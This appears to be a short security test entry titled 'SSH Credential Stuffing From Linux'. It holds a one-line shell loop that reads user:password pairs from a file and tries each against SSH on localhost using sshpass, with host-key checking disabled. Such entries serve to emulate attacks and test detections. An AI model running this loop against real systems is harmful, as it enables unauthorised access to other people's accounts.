# SSH Credential Stuffing From Linux (4f08197a-2a8a-472d-9589-cd2895ef22ad)
# As: user
# Expect: nothing
# Changed: only the first 100 of the names and passwords.
for unamepass in $(cat /tmp/credstuffuserpass.txt);do sshpass -p `echo $unamepass | cut -d":" -f2` ssh -o 'StrictHostKeyChecking=no' `echo $unamepass | cut -d":" -f1`@localhost;done
